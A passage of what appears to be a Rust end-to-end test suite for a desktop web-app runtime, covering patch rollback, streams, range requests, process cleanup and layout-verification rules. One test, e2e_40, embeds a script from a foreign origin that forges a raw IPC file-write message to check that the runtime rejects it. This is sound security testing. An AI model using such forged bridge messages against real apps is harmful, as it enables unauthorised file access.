    assert_eq!(verdict["summary"]["contracts_passed"], 1);
}

// ---------------------------------------------------------------------------
// G. The Session Behind `eval`, `act`, `patch` and `rollback`
// ---------------------------------------------------------------------------

#[test]
fn e2e_39_patch_leaves_nothing_behind_when_a_step_fails() {
    let registry = serve(|_| None);
    let app = TempApp::new("patch");
    app.write_manifest(&format!("[build]\nregistry = \"{registry}\"\n"));
    app.write(
        "index.html",
        &base_html(
            r#"<main><h1>Patch</h1></main><script type="module" src="./main.ts"></script>"#,
            "",
        ),
    );
    let v1 = "document.title = \"v1\";\nexport const later = () => import(\"nowhere\");\n";
    app.write("main.ts", v1);
    let session = Session::open(app);
    let patch = |file: &str, content: &str, mode: &str| {
        let args = ["patch", ".", "--file", file, "--content", content, mode];
        let out = session.0.run_potto(&[&args[..], &["--json"]].concat());
        let answer: Value = serde_json::from_slice(&out.stdout).unwrap();
        assert_eq!(answer["ok"], out.status.success(), "{answer}");
        answer
    };

    // A dependency that cannot be installed
    let manifest = session.read("app.toml");
    let with_dep = format!("{manifest}\n[deps]\nnowhere = \"1\"\n");
    let failed = patch("app.toml", &with_dep, "--atomic");
    assert_eq!(failed["stage"], "deps", "{failed}");
    assert_eq!(failed["rolled_back"], true, "{failed}");
    assert_eq!(session.read("app.toml"), manifest);
    assert!(!session.0.path().join("potto.lock").exists());

    // Code that fails when it runs
    let failed = patch("main.ts", "missing.call();\n", "--atomic");
    assert_eq!(failed["stage"], "runtime", "{failed}");
    assert_eq!(failed["rolled_back"], true, "{failed}");
    assert_eq!(session.read("main.ts"), v1);
    assert_eq!(session.js("document.title"), "v1");

    // The same, kept on request, and the way back
    let failed = patch("main.ts", "missing.call();\n", "--no-atomic");
    assert_eq!(failed["rolled_back"], false, "{failed}");
    assert_eq!(session.read("main.ts"), "missing.call();\n");
    let before = failed["snapshot_id"].as_str().unwrap();
    session.run(&["rollback", ".", before, "--json"]);
    assert_eq!(session.js("document.title"), "v1");

    let applied = patch("main.ts", "document.title = \"v2\";\n", "--atomic");
    assert_eq!(applied["ok"], true, "{applied}");
    assert_eq!(session.js("document.title"), "v2");
}

#[test]
fn e2e_40_the_system_answers_pages_of_the_app_only() {
    // The page of someone else does without the bridge and sends the message itself.
    let send = r#"
const send = (path) => (window.ipc ?? window.webkit?.messageHandlers.ipc ?? window.chrome.webview).postMessage(
  JSON.stringify({ type: "sys_rpc", id: "r_raw", method: "fs.writeText", params: { path, content: "x" } }));
"#;
    let foreign = serve(move |path| {
        let page = "try { send('./data/foreign.txt') } finally { parent.postMessage('sent', '*') }";
        (path == "/").then(|| format!("<!doctype html><script>{send}{page}</script>"))
    });
    let app = TempApp::new("own-pages");
    // An app with an HTTP sidecar may show pages from this computer.
    app.write_manifest(
        r#"
[permissions]
fs_write = ["./data"]

[sidecars.web]
path = "web"
protocol = "http"
"#,
    );
    app.write("data/.gitkeep", "");
    app.write(
        "part.html",
        r#"<!doctype html><script type="module">
import { fs } from "potto:sys";
await fs.writeText(`./data/${location.search.slice(1)}.txt`, "x");
</script>"#,
    );
    app.write(
        "index.html",
        &base_html(
            &format!(
                r#"<main><h1>Pages</h1><a href="https://example.com/">Elsewhere</a></main>
<iframe src="/part.html?frame"></iframe>
<script type="module">
  import {{ win }} from "potto:sys";
  {send}
  window.send = send;
  window.showForeign = () => {{
    addEventListener("message", (event) => {{ window.foreign = event.data; }});
    const frame = document.createElement("iframe");
    frame.src = "{foreign}/";
    document.body.append(frame);
  }};
  await win.open({{ label: "kid", url: "/part.html?window" }});
</script>"#
            ),
            "",
        ),
    );
    let session = Session::open(app);
    let written = |name: &str| {
        let file = session.0.path().join("data").join(name);
        (0..250).any(|_| {
            std::thread::sleep(Duration::from_millis(20));
            file.exists()
        })
    };
    assert!(written("frame.txt"));
    assert!(written("window.txt"));
    session.js("showForeign()");
    session.wait_for("window.foreign === 'sent'");
    // Sent later, in the same way
    session.js("send('./data/own.txt')");
    assert!(written("own.txt"));
    assert!(!session.0.path().join("data/foreign.txt").exists());

    // A link that leads out of the app does not replace it
    session.run(&["act", "--dir", ".", "click", "a", "--json"]);
    std::thread::sleep(Duration::from_millis(300));
    assert_eq!(
        session.js("document.querySelector('h1').textContent"),
        "Pages"
    );
}

#[test]
fn e2e_41_a_stream_belongs_to_the_window_that_asked_for_it() {
    let origin = serve(|path| Some(format!("for {path}")));
    let app = TempApp::new("streams");
    app.write_manifest("[permissions]\nnet = [\"127.0.0.1\"]\n");
    let page = |name: &str, then: &str| {
        let script = format!(
            r#"<main><h1>Streams</h1></main><script type="module">
import {{ net, win }} from "potto:sys";
window.heard = [];
win.onMessage((message) => heard.push(message.payload));
window.read = async (name) => {{
  let text = "";
  for await (const chunk of await net.fetchStream(`{origin}/${{name}}`)) text += chunk;
  return text;
}};
{then}
</script>"#
        );
        base_html(&script, &format!("<title>{name}</title>"))
    };
    let kid = "await win.emit('main', 'read', await read('kid'));";
    app.write("kid.html", &page("kid", kid));
    app.write("index.html", &page("main", ""));
    let session = Session::open(app);
    session.js("(await import('potto:sys')).win.open({ label: 'kid', url: '/kid.html' })");
    assert_eq!(session.js("read('main')"), "for /main");
    session.wait_for("heard.length");
    assert_eq!(session.js("heard"), serde_json::json!(["for /kid"]));
}

#[test]
fn e2e_42_media_players_can_read_a_file_in_parts() {
    let app = TempApp::new("ranges");
    app.write_manifest("[permissions]\nfs_read = [\"./data\"]\n");
    app.write("data/track.wav", "0123456789");
    app.write(
        "index.html",
        &base_html(
            r#"<main><h1>Media</h1></main><script type="module">
import { fs } from "potto:sys";
const url = await fs.url("./data/track.wav");
window.part = async (Range) => {
  const answer = await fetch(url, { headers: { Range } });
  return [answer.status, answer.headers.get("content-range"), await answer.text()];
};
</script>"#,
            "",
        ),
    );
    let session = Session::open(app);
    let part = |range: &str| session.js(&format!("part('bytes={range}')"));
    let expect = |status: u16, range: &str, text: &str| serde_json::json!([status, range, text]);
    assert_eq!(part("2-5"), expect(206, "bytes 2-5/10", "2345"));
    assert_eq!(part("7-"), expect(206, "bytes 7-9/10", "789"));
    assert_eq!(part("-2"), expect(206, "bytes 8-9/10", "89"));
    assert_eq!(part("10-")[0], 416);
}

#[cfg(unix)]
#[test]
fn e2e_43_the_processes_of_a_page_end_with_it() {
    let app = TempApp::new("reloads");
    app.write_manifest("[permissions]\nexec = [\"sleep\"]\n");
    // Only this test waits for that long
    let seconds = 7_000_000 + std::process::id();
    app.write(
        "index.html",
        &base_html(
            &format!(
                r#"<main><h1>Reloads</h1></main><script type="module">
import {{ exec }} from "potto:sys";
await exec.spawn("sleep", ["{seconds}"]);
window.started = true;
</script>"#
            ),
            "",
        ),
    );
    let session = Session::open(app);
    // More often than there may be processes at once
    for _ in 0..17 {
        let reloaded = session.run(&["eval", ".", "--headless", "--json"]);
        assert_eq!(reloaded["runtime_error_count"], 0, "{reloaded}");
        session.wait_for("window.started");
    }
    let running = Command::new("pgrep")
        .args(["-f", &format!("sleep {seconds}")])
        .output()
        .unwrap();
    let running = String::from_utf8(running.stdout).unwrap();
    assert_eq!(running.lines().count(), 1, "{running}");
}

#[test]
fn e2e_44_animations_come_to_their_end_in_a_hidden_window() {
    let app = TempApp::new("animations");
    app.write(
        "index.html",
        &base_html(
            r#"<main><h1>Animated</h1></main>"#,
            r#"<style>
@keyframes in { from { opacity: 0 } to { opacity: 1 } }
h1 { opacity: 0; animation: in .3s .1s forwards }
</style>"#,
        ),
    );
    let session = Session::open(app);
    session.wait_for("getComputedStyle(document.querySelector('h1')).opacity === '1'");
}

#[test]
fn e2e_45_a_page_that_hangs_can_be_fixed_in_the_same_session() {
    let app = TempApp::new("hang");
    let page = r#"<main><h1>Hang</h1></main><script type="module" src="./main.js"></script>"#;
    app.write("index.html", &base_html(page, ""));
    app.write("main.js", "document.title = \"v1\";\n");
    let session = Session::open(app);
    session.0.write("main.js", "for (;;) {}\n");
    let hung = session.run(&["eval", ".", "--headless", "--json"]);
    assert_eq!(hung["ok"], false, "{hung}");
    let error = hung["error"].as_str().unwrap_or_default();
    assert!(error.contains("did not finish starting"), "{hung}");

    session.0.write("main.js", "document.title = \"v2\";\n");
    let fixed = session.run(&["eval", ".", "--headless", "--json"]);
    assert_eq!(fixed["ok"], true, "{fixed}");
    assert_eq!(session.js("document.title"), "v2");
}

#[test]
fn e2e_46_commands_at_the_same_time_share_one_session() {
    let app = TempApp::new("together");
    app.write(
        "index.html",
        &base_html("<main><h1>Together</h1></main>", ""),
    );
    let session = Session(app);
    let answers: Vec<Value> = std::thread::scope(|scope| {
        let eval = || session.run(&["eval", ".", "--headless", "--json"]);
        let commands: Vec<_> = (0..5).map(|_| scope.spawn(eval)).collect();
        commands.into_iter().map(|c| c.join().unwrap()).collect()
    });
    assert!(answers.iter().all(|a| a["ok"] == true), "{answers:?}");
    // One session has loaded the app for each of them, and once when it started
    let loaded = answers.iter().filter_map(|a| a["reload_epoch"].as_u64());
    assert_eq!(loaded.max(), Some(6), "{answers:?}");
}

#[cfg(unix)]
#[test]
fn e2e_47_a_sidecar_that_was_stopped_stays_that_way() {
    use std::os::unix::fs::PermissionsExt;
    let app = TempApp::new("sidecar-stop");
    app.write_manifest(
        "[sidecars.flaky]\npath = \"flaky.sh\"\nprotocol = \"raw\"\nrestart = \"on-failure\"\n",
    );
    app.write(
        "flaky.sh",
        "#!/bin/sh\necho start >> \"$(dirname \"$0\")/starts.txt\"\nsleep 0.05\nexit 3\n",
    );
    let script = app.path().join("flaky.sh");
    fs::set_permissions(&script, fs::Permissions::from_mode(0o755)).unwrap();
    app.write(
        "index.html",
        &base_html(
            r#"<main><h1>Sidecar</h1></main><script type="module">
import { sidecar } from "potto:sys";
window.sidecar = sidecar;
window.exits = [];
sidecar.onExit((exit) => exits.push(exit.restarting));
await sidecar.start("flaky");
</script>"#,
            "",
        ),
    );
    let session = Session::open(app);
    // The next start is almost half a second away
    session.wait_for("exits.length >= 2");
    let stopped = session.js("sidecar.stop('flaky')");
    assert_eq!(stopped["stopped"], true, "{stopped}");
    let starts = session.read("starts.txt").lines().count();
    std::thread::sleep(Duration::from_millis(1500));
    assert_eq!(session.read("starts.txt").lines().count(), starts);
    assert_eq!(session.js("exits.at(-1)"), false);
}

/// Agents run a command in a shell, often together with a filter, and read its output to the end.
#[test]
fn e2e_48_nobody_waits_for_the_session_that_a_command_leaves_behind() {
    let app = TempApp::new("output");
    app.write("index.html", &base_html("<main><h1>Output</h1></main>", ""));
    let session = Session(app);
    let potto = Path::new(env!("CARGO_BIN_EXE_potto")).parent().unwrap();
    let path = std::env::var_os("PATH").unwrap_or_default();
    let dirs = std::iter::once(potto.to_path_buf()).chain(std::env::split_paths(&path));
    let (shell, flag) = if cfg!(windows) {
        ("cmd", "/C")
    } else {
        ("sh", "-c")
    };
    let mut command = Command::new(shell);
    command
        .args([flag, "potto eval . --headless --json | sort"])
        .env("PATH", std::env::join_paths(dirs).unwrap())
        .current_dir(session.0.path());

    let (tx, rx) = std::sync::mpsc::channel();
    std::thread::spawn(move || tx.send(command.output()));
    let out = rx
        .recv_timeout(Duration::from_secs(60))
        .expect("the session keeps the output open")
        .unwrap();
    let answer: Value = serde_json::from_slice(&out.stdout).unwrap_or_else(|_| panic!("{out:?}"));
    assert_eq!(answer["cold_start"], true, "{answer}");
}

#[test]
fn e2e_49_overlay_titlebar_traffic_light_occlusion_and_safe_area_css() {
    let app = TempApp::new("overlay-titlebar");
    app.write_manifest("titlebar = \"overlay\"\n");
    app.write(
        "index.html",
        &base_html(
            r#"
<header id="hdr" data-potto-drag-region style="height:40px;padding:6px 12px;display:flex;align-items:center;gap:8px;">
  <button id="btn-prev" type="button" style="width:30px;height:28px;">←</button>
  <span>Level 1</span>
</header>
<main style="padding:20px;"><h1>Overlay Collision</h1></main>
"#,
            "",
        ),
    );

    let (ok, verdict, _) = app.verify_json(&[]);
    assert!(
        !ok,
        "overlay traffic-light button collision must fail standard verify: {verdict}"
    );
    let rules = blocker_rules(&verdict);
    assert!(
        rules.iter().any(|r| r == "ui.titlebar_occlusion"),
        "expected ui.titlebar_occlusion blocker, got: {rules:?} ({verdict})"
    );

    // Padding left beyond the traffic-light safe zone resolves the blocker cleanly.
    app.write(
        "index.html",
        &base_html(
            r#"
<header id="hdr" data-potto-drag-region style="height:40px;padding:6px 16px 6px var(--potto-titlebar-safe-left, 80px);display:flex;align-items:center;gap:8px;">
  <button id="btn-prev" type="button" style="width:30px;height:28px;">←</button>
  <span id="safe-probe">Level 1</span>
</header>
<main style="padding:20px;"><h1>Overlay Safe</h1></main>
"#,
            if cfg!(target_os = "macos") {
                ""
            } else {
                "<style>:root { --potto-titlebar-safe-left: 80px; }</style>"
            },
        ),
    );
    if cfg!(target_os = "macos") {
        app.write(
            "potto.verify.toml",
            r#"[[contract]]
name = "macos_safe_area_vars_injected"
ensures = [
  "js(getComputedStyle(document.documentElement).getPropertyValue('--potto-titlebar-safe-left').trim() === '78px')",
  "js(getComputedStyle(document.documentElement).getPropertyValue('--potto-titlebar-safe-top').trim() === '38px')",
]
"#,
        );
    }
    let (ok2, verdict2, _) = app.verify_json(&[]);
    assert!(ok2, "padded overlay header should pass: {verdict2}");
}

#[test]
fn e2e_50_fixed_desktop_shell_vertical_and_clipped_canvas_overflow_caught_in_standard() {
    let app = TempApp::new("vertical-overflow");
    app.write(
        "index.html",
        &base_html(
            r##"
<div class="shell">
  <header class="top"><span>Stage 1</span></header>
  <div class="stage">
    <canvas id="game" width="760" height="600" style="width:760px;height:600px;background:#1e293b;"></canvas>
  </div>
  <footer class="bottom">
    <span id="sub">Find the 1-pixel flaw</span>
    <button id="skip-btn" type="button">Skip</button>
  </footer>
</div>
<script type="module">
  const ctx = document.getElementById("game").getContext("2d");
  ctx.fillStyle = "#38bdf8";
  ctx.fillRect(20, 20, 200, 140);
</script>
"##,
            r#"<style>
html, body { margin: 0; width: 100%; height: 100%; overflow: hidden; }
.shell { height: 100%; display: flex; flex-direction: column; gap: 10px; padding: 12px; overflow: hidden; box-sizing: border-box; }
.top, .bottom { flex-shrink: 0; height: 36px; display: flex; align-items: center; justify-content: space-between; }
.stage { flex: 1 1 auto; display: flex; align-items: center; justify-content: center; }
</style>"#,
        ),
    );
    app.write(
        "potto.verify.toml",
        r#"[[contract]]
name = "must_not_overflow"
ensures = ["no_overflow"]
"#,
    );

    let (ok, verdict, _) = app.verify_json(&[]);
    assert!(
        !ok,
        "vertical overflow in 100% overflow:hidden shell must block standard verify: {verdict}"
    );
    let rules = blocker_rules(&verdict);
    assert!(
        rules.iter().any(|r| r == "ui.no_overflow"),
        "expected ui.no_overflow blocker, got: {rules:?} ({verdict})"
    );
    assert!(
        rules.iter().any(|r| r == "contract.must_not_overflow"),
        "no_overflow predicate must also catch vertical desktop overflow: {rules:?}"
    );

    // Constraining canvas height so bottom bar stays inside the 640px window passes cleanly.
    app.write(
        "index.html",
        &base_html(
            r##"
<div class="shell">
  <header class="top"><span>Stage 1</span></header>
  <div class="stage">
    <canvas id="game" width="760" height="480" style="width:760px;height:480px;background:#1e293b;"></canvas>
  </div>
  <footer class="bottom">
    <span id="sub">Find the 1-pixel flaw</span>
    <button id="skip-btn" type="button">Skip</button>
  </footer>
</div>
<script type="module">
  const ctx = document.getElementById("game").getContext("2d");
  ctx.fillStyle = "#38bdf8";
  ctx.fillRect(20, 20, 200, 140);
</script>
"##,
            r#"<style>
html, body { margin: 0; width: 100%; height: 100%; overflow: hidden; }
.shell { height: 100%; display: flex; flex-direction: column; gap: 10px; padding: 12px; overflow: hidden; box-sizing: border-box; }
.top, .bottom { flex-shrink: 0; height: 36px; display: flex; align-items: center; justify-content: space-between; }
.stage { flex: 1 1 0; min-height: 0; overflow: hidden; display: flex; align-items: center; justify-content: center; }
</style>"#,
        ),
    );
    let (ok2, verdict2, _) = app.verify_json(&[]);
    assert!(ok2, "constrained shell must pass: {verdict2}");
}

#[test]
fn e2e_51_horizontal_overflow_inside_overflow_hidden_body_not_silenced() {
    let app = TempApp::new("hidden-body-x-overflow");
    app.write(
        "index.html",
        &base_html(
            r#"
<div style="display:flex;flex-wrap:nowrap;gap:20px;padding:16px;">
  <div style="flex:0 0 920px;height:40px;background:#1e293b;">Spacer</div>
  <button id="chopped-btn" type="button" style="flex:0 0 140px;height:40px;">Chopped Action</button>
</div>
"#,
            "<style>html, body { margin: 0; overflow: hidden; }</style>",
        ),
    );

    let (ok, verdict, _) = app.verify_json(&[]);
    assert!(
        !ok,
        "button chopped horizontally by body overflow:hidden must fail standard: {verdict}"
    );
    assert!(
        blocker_rules(&verdict)
            .iter()
            .any(|r| r == "ui.no_overflow"),
        "verdict={verdict}"
    );

    // Migrated profile keeps layout overflow non-blocking for legacy apps.
    let (ok_mig, verdict_mig, _) = app.verify_json(&["--profile", "migrated"]);
    assert!(
        ok_mig,
        "migrated profile must keep overflow advisory: {verdict_mig}"
    );
}

#[test]
fn e2e_52_resizable_window_auto_audits_explicit_min_width_and_min_height() {
    let app = TempApp::new("auto-min-viewport");
    app.write_manifest("min_width = 520\nmin_height = 480\nresizable = true\n");
    app.write(
        "index.html",
        &base_html(
            r#"
<main style="padding:16px;">
  <div id="fixed-toolbar" style="width:680px;height:44px;background:#334155;color:#fff;display:flex;align-items:center;padding:0 12px;">
    Fixed 680px toolbar fits 960px but overflows promised 520px min_width
  </div>
</main>
"#,
            "",
        ),
    );

    let (ok, verdict, _) = app.verify_json(&[]);
    assert!(
        !ok,
        "explicit min_width=520 overflow must fail automatic secondary viewport pass: {verdict}"
    );
    let vps = verdict["viewports"].as_array().expect("viewports array");
    assert_eq!(vps.len(), 2, "expected 960x640 + 520x480 passes: {vps:?}");
    assert_eq!(vps[0]["viewport"], "960x640");
    assert_eq!(vps[0]["blockers"], 0, "primary viewport is clean: {vps:?}");
    assert_eq!(vps[1]["viewport"], "520x480");
    assert!(
        vps[1]["blockers"].as_u64().unwrap_or(0) >= 1,
        "min viewport must report blocker: {vps:?}"
    );
}

#[test]
fn e2e_53_fuzz_catches_newly_introduced_layout_overlap_in_standard() {
    let app = TempApp::new("fuzz-layout-regression");
    app.write(
        "index.html",
        &base_html(
            r#"
<main style="padding:20px;">
  <button id="open-bad" type="button">Open Broken Panel</button>
  <div id="panel" style="display:none;position:relative;margin-top:20px;height:60px;">
    <button id="a" type="button" style="position:absolute;left:10px;top:10px;width:120px;height:36px;">Action A</button>
    <button id="b" type="button" style="position:absolute;left:30px;top:14px;width:120px;height:36px;">Action B</button>
  </div>
</main>
<script type="module">
  document.getElementById("open-bad").addEventListener("click", () => {
    document.getElementById("panel").style.display = "block";
  });
</script>
"#,
            "",
        ),
    );

    let (ok, verdict, _) = app.verify_json(&["--fuzz", "3", "--seed", "7"]);
    assert!(
        !ok,
        "fuzz must catch newly revealed interactive overlap in standard profile: {verdict}"
    );
    assert!(
        blocker_rules(&verdict)
            .iter()
            .any(|r| r == "fuzz.layout_overlap"),
        "verdict={verdict}"
    );
}

#[test]
fn e2e_54_contract_not_syntax_and_inspect_wait_ms() {
    let app = TempApp::new("not-predicates-and-inspect-wait");
    app.write(
        "index.html",
        &base_html(
            r#"
<main style="padding:20px;">
  <button id="disabled-btn" type="button" disabled>Locked</button>
  <div id="drawer" class="panel" style="display:none;">Hidden Drawer</div>
  <div id="mount-slot"></div>
</main>
<script type="module">
  setTimeout(() => {
    const badge = document.createElement("button");
    badge.id = "late-btn";
    badge.textContent = "Ready After 120ms";
    document.getElementById("mount-slot").appendChild(badge);
  }, 120);
</script>
"#,
            "",
        ),
    );
    app.write(
        "potto.verify.toml",
        r##"[[contract]]
name = "english_not_predicates"
requires = [
  "not visible('#drawer')",
  "not exists('#nonexistent')",
  "not has_class('#drawer', 'open')",
  "not clickable('#disabled-btn')",
]
actions = [{ op = "wait_for", target = "#late-btn", timeout_ms = 1500 }]
ensures = ["visible('#late-btn')", "clickable('#late-btn')"]
"##,
    );

    let (ok, verdict, _) = app.verify_json(&[]);
    assert!(ok, "not predicates should pass cleanly: {verdict}");

    let session = Session::open(app);
    let inspected = session.run(&["inspect", ".", "--wait-ms", "260", "--json"]);
    let has_late = inspected["interactive_targets"]
        .as_array()
        .map(|arr| arr.iter().any(|t| t["selector"] == "#late-btn"))
        .unwrap_or(false);
    assert!(
        has_late,
        "potto inspect --wait-ms 260 must observe #late-btn: {inspected}"
    );
}

#[test]
fn e2e_55_true_negative_offscreen_css_carousel_and_collapsed_accordion_no_false_overflow() {
    let app = TempApp::new("carousel-accordion-clean");
    app.write(
        "index.html",
        &base_html(
            r#"
<div class="app-shell">
  <div class="bg-orb" style="position:absolute;right:-200px;bottom:-180px;width:420px;height:420px;pointer-events:none;background:rgba(99,102,241,0.15);"></div>
  <h1>Clean Fixed Shell</h1>
  <div class="carousel" style="width:360px;height:80px;overflow:hidden;position:relative;">
    <div class="track" style="display:flex;width:720px;transform:translateX(-360px);">
      <div style="width:360px;flex-shrink:0;"><button id="slide-1" type="button">Slide 1</button></div>
      <div style="width:360px;flex-shrink:0;"><button id="slide-2" type="button">Slide 2</button></div>
    </div>
  </div>
  <div class="accordion-closed" style="max-height:0;overflow:hidden;">
    <button id="acc-btn" type="button">Collapsed Action</button>
  </div>
</div>
"#,
            r#"<style>
html, body { margin: 0; width: 100%; height: 100%; overflow: hidden; }
.app-shell { position: relative; width: 100%; height: 100%; padding: 24px; overflow: hidden; box-sizing: border-box; }
</style>"#,
        ),
    );

    let (ok, verdict, _) = app.verify_json(&["--profile", "strict"]);
    assert!(
        ok,
        "offscreen CSS-translated carousel slide, collapsed 0px accordion, and pointer-events:none orb must NOT trigger false overflow even in strict: {verdict}"
    );
}

#[test]
fn e2e_56_potto_init_starter_passes_dual_viewport_and_overlay_audit() {
    let app = TempApp::new("init-scaffold-verify");
    fs::remove_file(app.path().join("app.toml")).unwrap();
    let init_out = app.run_potto(&["init", ".", "--template", "ts", "--no-sync", "--json"]);
    assert!(
        init_out.status.success(),
        "potto init failed: {}",
        String::from_utf8_lossy(&init_out.stderr)
    );
    let (ok, verdict, _) = app.verify_json(&[]);
    assert!(
        ok,
        "potto init starter template must pass dual-viewport + overlay titlebar verify out of the box: {verdict}"
    );
    let vps = verdict["viewports"].as_array().unwrap();
    assert_eq!(
        vps.len(),
        2,
        "starter declares min_width=480, min_height=360: {verdict}"
    );
}
